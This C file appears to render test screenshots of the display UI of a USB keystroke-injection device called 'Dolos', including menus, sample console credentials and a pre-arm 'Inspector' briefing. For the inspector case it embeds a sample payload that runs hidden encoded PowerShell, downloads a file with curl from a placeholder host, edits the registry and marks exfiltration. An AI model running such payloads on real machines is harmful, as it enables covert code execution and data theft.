#include "dui.h"
#include "dconfig.h"
#include "inspect.h"
#include "bmp.h"
#include <string.h>
#include <stdio.h>
static uint16_t buf[240 * 135];
static void save(const char *dir, const char *name, const dui_state_t *st, int splash)
{
    canvas_t cv; cv_init(&cv, buf, 240, 135);
    if (splash) dui_render_splash(&cv); else dui_render(&cv, st);
    char path[512]; snprintf(path, sizeof(path), "%s/%s", dir, name);
    bmp_write(path, &cv, 3);
    printf("  %s (oob=%u)\n", name, cv.oob);
}
int main(int argc, char **argv)
{
    const char *dir = argc > 1 ? argv[1] : ".";
    dui_state_t st; memset(&st, 0, sizeof(st));
    st.payload_name = "PAYLOAD.TXT"; st.total_lines = 14; st.usb_mounted = true;
    save(dir, "dui_splash.bmp", &st, 1);
    st.mode = DUI_SAFE;                      save(dir, "dui_safe.bmp", &st, 0);
    st.mode = DUI_ARMED;                     save(dir, "dui_armed.bmp", &st, 0);
    st.mode = DUI_COUNTDOWN; st.countdown=2; save(dir, "dui_countdown.bmp", &st, 0);
    st.mode = DUI_RUNNING; st.cur_line = 8;  save(dir, "dui_running.bmp", &st, 0);
    st.mode = DUI_DONE;                      save(dir, "dui_done.bmp", &st, 0);

    /* settings menu */
    dolos_config_t mcfg; config_defaults(&mcfg); mcfg.wifi_on = true;
    snprintf(mcfg.loadout, sizeof(mcfg.loadout), "Win Demo");
    st.mode = DUI_MENU; st.menu_sel = 3; st.cfg = &mcfg;   /* LOADOUT row */
    save(dir, "dui_menu.bmp", &st, 0);

    /* console info: QR + credentials */
    st.mode = DUI_INFO; st.wifi_on = true; st.console_up = true;
    st.wifi_ssid = "Dolos-7C21"; st.wifi_key = "CG6892MXQ3JHTN4P";
    st.admin_user = "admin"; st.admin_pw = "5NFVH6RQ2WKMDX";
    save(dir, "dui_console.bmp", &st, 0);

    /* the pre-arm Inspector briefing, on a payload with several danger classes */
    memset(&st, 0, sizeof(st));
    st.usb_mounted = true; st.layout = "US"; st.speed = "BALANCED";
    static payload_summary_t sum;
    payload_inspect(
        "REM @title Grab the Wi-Fi keys\n"
        "REM @category recon\n"
        "GUI r\nDELAY 500\nSTRING powershell\nENTER\n"
        "DELAY 800\nSTRING powershell -w hidden -enc ZQBjAGgAbwA\nENTER\n"
        "STRING curl http://host/loot -o x\nENTER\n"
        "STRING reg add HKCU\\Software\\X /v Y\nENTER\n"
        "EXFIL marker\nWHILE ($i < 3)\nSTRING $i\nEND_WHILE\n",
        LAYOUT_US, OS_WINDOWS, SPEED_BALANCED, 40, &sum);
    st.mode = DUI_INSPECT; st.summary = &sum; st.payload_name = "RECON.TXT";
    save(dir, "dui_inspect.bmp", &st, 0);
    /* and the degenerate case: no summary pointer must not crash or draw oob */
    st.summary = NULL; save(dir, "dui_inspect_nosum.bmp", &st, 0);
    return 0;
}
